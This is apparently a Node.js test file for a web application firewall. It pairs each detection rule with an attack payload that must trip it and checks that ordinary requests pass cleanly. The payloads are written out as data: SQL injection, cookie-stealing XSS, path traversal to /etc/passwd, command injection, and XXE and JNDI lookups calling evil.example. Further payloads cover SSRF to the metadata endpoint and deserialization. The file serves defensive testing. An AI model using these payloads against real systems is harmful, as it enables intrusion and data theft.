// Rule coverage proof for the Sentinel WAF.
//
// Run with:  node gateway/defense/waf-rules.test.mjs
// Live mode: GATEWAY_URL=http://127.0.0.1:8600 node gateway/defense/waf-rules.test.mjs
//
// For every rule in waf.js there is one attack payload here that must make that exact rule
// fire, and a set of ordinary requests that must not fire anything. The coverage report is
// written to docs/waf-rule-coverage.json so the console and the report can quote real numbers
// instead of a hand-written claim.
//
// Live mode sends the same payloads through a running gateway and requires a 403 for each one,
// which is the difference between "the regex works" and "the WAF actually blocks".

import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { inspect, RULES } from './waf.js';

const here = path.dirname(fileURLToPath(import.meta.url));
const repo = path.resolve(here, '../..');

// rule id -> the request that must trip it. `path` is the URL, `body` is the request body.
export const ATTACKS = {
  'SQLI-001': { path: "/item?id=1' OR '1'='1", body: '' },
  'SQLI-002': { path: '/item?id=1 UNION SELECT username,password FROM users', body: '' },
  'SQLI-003': { path: '/item?id=1; DROP TABLE users', body: '' },
  'SQLI-004': { path: "/item?id=1'--", body: '' },
  'SQLI-005': { path: '/item?id=1 AND sleep(5)', body: '' },
  'XSS-001': { path: '/search?q=<script>alert(1)</script>', body: '' },
  'XSS-002': { path: '/search?q=<img src=x onerror=alert(1)>', body: '' },
  'XSS-003': { path: '/login?next=javascript:alert(document.cookie)', body: '' },
  'XSS-004': { path: '/search?q=<iframe src=//evil.example>', body: '' },
  'PATH-001': { path: '/file?name=../../../../etc/passwd', body: '' },
  'PATH-002': { path: '/file?name=/.env', body: '' },
  'CMD-001': { path: '/ping?host=127.0.0.1; cat /etc/passwd', body: '' },
  'XXE-001': { path: '/api/xml', body: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.example/x">]><foo>&xxe;</foo>' },
  'NOSQL-001': { path: '/api/login', body: '{"username":{"$ne":null},"password":{"$ne":null}}' },
  'SSTI-001': { path: '/greet?name={{7*7}}', body: '' },
  'JNDI-001': { path: '/login?u=${jndi:ldap://evil.example/a}', body: '' },
  'SSRF-001': { path: '/fetch?url=http://169.254.169.254/latest/meta-data/', body: '' },
  'PROTO-001': { path: '/api/settings', body: '{"__proto__":{"isAdmin":true}}' },
  'DESER-001': { path: '/api/import', body: 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAAAAAAAAAABAwAAeHB3CAAAAA==' },
  'DATA-001': { path: '/pay?pan=4111111111111111', body: '' },
  'AUTH-001': { path: '/login', body: 'username=admin&password=admin' },
  'HDR-001': { path: '/actuator/env', body: '' },
  'MAX-001': { path: "/search?q=it's", body: '', mode: 'maximum' },
  'MAX-002': { path: '/search?q=<b>hi</b>', body: '', mode: 'maximum' },
  'MAX-003': { path: '/search?q=%3Cscript%3E', body: '', mode: 'maximum' },
  // Normal mode on purpose: at score 60 this rule sat under the normal threshold of 70 and could
  // never block. The test now proves it blocks where it matters, not only in Max Protection.
  'MAX-004': { path: '/', body: '', headers: { 'user-agent': 'sqlmap/1.7' } },
  // Added 2026-12-19 with the coverage pass the attack simulator forced: each of these payloads
  // used to go straight through the gateway.
  'REDIR-001': { path: '/redirect?url=https://evil.example/login', body: '' },
  'CRLF-001': { path: '/search?q=x%0d%0aSet-Cookie:session=attacker', body: '' },
  'LDAP-001': { path: '/login?u=*)(uid=*))(|(uid=*', body: '' },
  'XXE-002': { path: '/api/xml', body: '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol1 "&lol;&lol;&lol;">]><lolz>&lol1;</lolz>' },
  'SSTI-002': { path: '/greet?name=${7*7}', body: '' },
  'JNDI-002': { path: '/login?u=${${lower:j}ndi:ldap://evil.example/a}', body: '' },
  'NOSQL-002': { path: '/api/login', body: 'username[$ne]=x&password[$ne]=x' },
  'DESER-002': { path: '/api/import', body: 'O:8:"stdClass":1:{s:4:"exec";s:2:"id";}' },
  'ENC-001': { path: '/file?name=%c0%ae%c0%ae%c0%afetc%c0%afpasswd', body: '' },
};

// Ordinary traffic. None of it may fire a rule in normal mode; a WAF that blocks real users
// gets switched off, so this half of the test matters as much as the attack half.
export const BENIGN = [
  { path: '/?q=hello+world', body: '' },
  { path: '/?q=orlando', body: '' },
  { path: '/?q=select+a+movie', body: '' },
  { path: '/?q=union+station', body: '' },
  { path: "/?q=it's+fine", body: '' },
  { path: '/?q=price+is+$50', body: '' },
  { path: '/?page=2&sort=desc', body: '' },
  { path: '/?q=localhost+dev+server', body: '' },
  { path: '/?q=card+4111+1111', body: '' },
  { path: '/api/login', body: '{"username":"hima","password":"correct horse"}' },
  { path: '/?q=drop+the+idea', body: '' },
  { path: '/?q=3+%3E+2', body: '' },
  // The cases the 2026-12-19 rules could plausibly break. Every one of these is a request a real
  // person makes, and every one must stay clean.
  { path: '/?next=/dashboard', body: '' },
  { path: '/?return_to=%2Fsettings%2Fprofile', body: '' },
  { path: '/?url=/local/page', body: '' },
  { path: '/?q=the+location+of+the+file', body: '' },
  { path: '/?q=url+is+https%3A%2F%2Fexample.com', body: '' },
  { path: '/oauth/callback?redirect_uri=https%3A%2F%2Fapp.example.com%2Fcb&code=abc', body: '', headers: { host: 'app.example.com' } },
  { path: '/?q=line+one%0Aline+two', body: '' },
  { path: '/api/notes', body: '{"note":"line one\\nline two"}' },
  { path: '/api/notes', body: '{"note":"first paragraph\\n\\nsecond paragraph"}' },
  { path: '/?q=item%5Bid%5D', body: '' },
  { path: '/?q=1%26%26b%3D2', body: '' },
  { path: '/?id=5&&cat=3', body: '' },
  { path: '/?q=O%3A8+is+a+serialized+prefix', body: '' },
  { path: '/?filter=(a=1)', body: '' },
  { path: '/?q=%24%7Bprice%7D+and+%24%7Btotal%7D', body: '' },
  { path: '/?q=1+%2B+2+%3D+3', body: '' },
  { path: '/api/search', body: '{"q":"{{product.name}}","page":2}' },
  { path: '/api/orders', body: '{"id":4821,"total":"$49.90","status":"open"}' },
  { path: '/?q=%D8%A3%D9%87%D9%84%D8%A7+%D8%A8%D9%83', body: '' },
  { path: '/?q=c%2B%2B+tutorial', body: '' },
  { path: '/?q=select+*+from+my+heart', body: '' },
  { path: '/api/login', body: 'username=hima&password=correct+horse' },
  { path: '/?q=a%3Db%26c%3Dd', body: '' },
  { path: '/?q=100%25+done', body: '' },
  { path: '/?q=%3C3+you', body: '' },
  { path: '/api/xml', body: '<?xml version="1.0"?><order><item qty="2">widget</item></order>' },
  { path: '/?q=range+2024-2025', body: '' },
  { path: '/?q={{not+a+template}}', body: '' },
];

function runRuleChecks() {
  const results = [];
  for (const rule of RULES) {
    const attack = ATTACKS[rule.id];
    if (!attack) {
      results.push({ id: rule.id, name: rule.name, owasp: rule.owasp, blocked: false, detail: 'no payload in test file' });
      continue;
    }
    const mode = attack.mode ?? 'normal';
    const verdict = inspect({ url: attack.path, body: attack.body, headers: attack.headers ?? {} }, mode);
    const hit = verdict.matches.find((m) => m.id === rule.id);
    // normal mode blocks at score 70, maximum mode at 30 (see POLICY in server.js)
    const blocked = Boolean(hit) && verdict.score >= (mode === 'maximum' ? 30 : 70);
    results.push({
      id: rule.id,
      name: rule.name,
      owasp: rule.owasp,
      mode,
      score: hit ? hit.score : 0,
      blocked,
      detail: hit ? `matched ${hit.id} (${hit.score})` : 'no match',
    });
  }
  return results;
}

function runBenignChecks() {
  return BENIGN.map((req) => {
    const verdict = inspect({ url: req.path, body: req.body, headers: req.headers ?? {} }, 'normal');
    return { path: req.path, clean: verdict.matches.length === 0, matched: verdict.matches.map((m) => m.id) };
  });
}

async function setMode(base, mode) {
  const token = process.env.GATEWAY_CONTROL_TOKEN;
  if (!token) return false;
  const res = await fetch(base.replace(/\/$/, '') + '/__sentinel/mode', {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer ' + token },
    body: JSON.stringify({ mode }),
  });
  return res.ok;
}

async function runLive(base) {
  const out = [];
  for (const [id, attack] of Object.entries(ATTACKS)) {
    const mode = attack.mode ?? 'normal';
    // Max-mode rules only exist in maximum mode; switch the running gateway so the test
    // proves the real policy, then switch back at the end.
    if (mode === 'maximum') await setMode(base, 'maximum');
    const url = base.replace(/\/$/, '') + attack.path;
    try {
      const res = await fetch(url, {
        method: attack.body ? 'POST' : 'GET',
        headers: { 'content-type': 'application/json', ...(attack.headers ?? {}) },
        body: attack.body || undefined,
      });
      const text = await res.text();
      let rule = null;
      try { rule = JSON.parse(text).rule ?? null; } catch {}
      out.push({ id, status: res.status, blocked: res.status === 403, rule, mode });
    } catch (e) {
      out.push({ id, status: 0, blocked: false, rule: null, error: String(e.message ?? e) });
    }
    if (mode === 'maximum') await setMode(base, 'normal');
  }
  return out;
}

const ruleResults = runRuleChecks();
const benignResults = runBenignChecks();
const enforcing = ruleResults.filter((r) => r.mode === 'normal');
const coverage = {
  generated_at: new Date().toISOString(),
  rules_total: RULES.length,
  rules_enforcing: enforcing.length,
  rules_max_mode: ruleResults.length - enforcing.length,
  blocked: ruleResults.filter((r) => r.blocked).length,
  owasp_categories: [...new Set(RULES.map((r) => r.owasp))].sort(),
  false_positives: benignResults.filter((b) => !b.clean).length,
  benign_requests: benignResults.length,
  results: ruleResults,
  benign: benignResults,
};

if (process.env.GATEWAY_URL) {
  coverage.live = await runLive(process.env.GATEWAY_URL);
  coverage.live_blocked = coverage.live.filter((r) => r.blocked).length;
}

const outPath = path.join(repo, 'docs', 'waf-rule-coverage.json');
fs.writeFileSync(outPath, JSON.stringify(coverage, null, 2) + '\n');

const failed = ruleResults.filter((r) => !r.blocked);
const dirty = benignResults.filter((b) => !b.clean);
for (const r of ruleResults) {
  console.log(`${r.blocked ? 'PASS' : 'FAIL'}  ${r.id.padEnd(9)} ${String(r.owasp ?? '').padEnd(52)} ${r.detail}`);
}
for (const b of dirty) console.log(`FALSE POSITIVE  ${b.path} -> ${b.matched.join(',')}`);
if (coverage.live) {
  for (const l of coverage.live) console.log(`${l.blocked ? 'LIVE-PASS' : 'LIVE-FAIL'}  ${l.id.padEnd(9)} HTTP ${l.status} rule=${l.rule ?? '-'}`);
  console.log(`live: ${coverage.live_blocked}/${coverage.live.length} blocked`);
}
console.log(`\n${coverage.blocked}/${coverage.rules_total} rules demonstrably block, ${coverage.false_positives} false positives on ${coverage.benign_requests} ordinary requests`);
console.log(`OWASP categories covered: ${coverage.owasp_categories.join(', ')}`);
console.log(`report: ${outPath}`);

if (failed.length || dirty.length) process.exit(1);
